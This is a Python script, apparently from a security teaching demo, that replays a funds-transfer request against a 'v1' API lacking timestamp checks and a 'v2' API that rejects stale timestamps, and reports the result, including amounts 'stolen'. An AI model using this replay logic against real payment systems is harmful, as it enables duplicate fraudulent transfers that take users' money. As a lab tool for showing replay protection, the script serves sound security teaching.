#!/usr/bin/env python3
"""
Replay Attack Script
Attempts to replay a captured request after the timestamp expires.
"""
import argparse
import json
import requests
import sys
import time

def run_replay_attack(target_url: str, token: str, from_user_id: int = 1, to_user_id: int = 2, amount: float = 100):
    """
    Execute replay attack: Send same request twice.
    V1 should accept both. V2 should reject with expired timestamp.
    
    Args:
        target_url: API base URL
        token: Authentication token
        from_user_id: Source user ID
        to_user_id: Destination user ID
        amount: Transfer amount
    """
    try:
        # Determine API version
        api_version = "v1" if "/v1/" in target_url else "v2"
        
        url = f"{target_url}/transfer"
        payload = {"to_user_id": to_user_id, "amount": amount}
        
        if api_version == "v1":
            payload["from_user_id"] = from_user_id
            headers = {}
        else:
            # V2: Use old timestamp to trigger replay protection
            old_timestamp = "2026-01-01T10:00:00"  # Very old timestamp
            headers = {
                "Authorization": f"Bearer {token}",
                "X-Timestamp": old_timestamp
            }
        
        # Attempt to replay the request
        response = requests.post(url, json=payload, headers=headers, timeout=60)
        
        # Analyze results
        if response.status_code == 200:
            if api_version == "v1":
                # V1: Try sending again (replay)
                response2 = requests.post(url, json=payload, headers=headers, timeout=60)
                if response2.status_code == 200:
                    return {
                        "success": True,
                        "message": f"🚨 REPLAY ATTACK SUCCESSFUL! Same request accepted twice (user {from_user_id} → user {to_user_id}, {amount} FCFA).",
                        "details": {
                            "from_user_id": from_user_id,
                            "to_user_id": to_user_id,
                            "amount": amount,
                            "replays_successful": 2,
                            "total_stolen": amount * 2,
                            "status_code": response.status_code,
                            "vulnerability": "No timestamp verification",
                            "severity": "CRITICAL"
                        }
                    }
            return {
                "success": True,
                "message": "🚨 REPLAY ATTACK SUCCESSFUL! Request accepted.",
                "details": {
                    "status_code": response.status_code,
                    "response": response.json()
                }
            }
        elif response.status_code == 403:
            return {
                "success": False,
                "message": "✅ REPLAY ATTACK BLOCKED! Request rejected due to expired timestamp.",
                "details": {
                    "status_code": response.status_code,
                    "protection": "Timestamp verification (max 10s)"
                }
            }
        elif response.status_code == 400:
            return {
                "success": False,
                "message": "✅ REPLAY ATTACK BLOCKED! Invalid timestamp format.",
                "details": {
                    "status_code": response.status_code
                }
            }
        else:
            return {
                "success": False,
                "message": f"Attack failed with status {response.status_code}",
                "details": {
                    "status_code": response.status_code,
                    "response": response.text
                }
            }
    
    except requests.exceptions.RequestException as e:
        return {
            "success": False,
            "message": f"Network error: {str(e)}",
            "details": {"error": str(e)}
        }
    except Exception as e:
        return {
            "success": False,
            "message": f"Attack execution failed: {str(e)}",
            "details": {"error": str(e)}
        }

def main():
    parser = argparse.ArgumentParser(description="Replay Attack Simulation")
    parser.add_argument("--target", required=True, help="Target API URL (e.g., http://localhost:8000/v1)")
    parser.add_argument("--token", required=True, help="Authentication token")
    parser.add_argument("--from-user", type=int, default=1, help="Source user ID (default: 1)")
    parser.add_argument("--to-user", type=int, default=2, help="Destination user ID (default: 2)")
    parser.add_argument("--amount", type=float, default=100, help="Transfer amount (default: 100)")
    
    args = parser.parse_args()
    
    result = run_replay_attack(args.target, args.token, args.from_user, args.to_user, args.amount)
    print(json.dumps(result, indent=2))
    
    sys.exit(0 if result["success"] else 1)

if __name__ == "__main__":
    main()
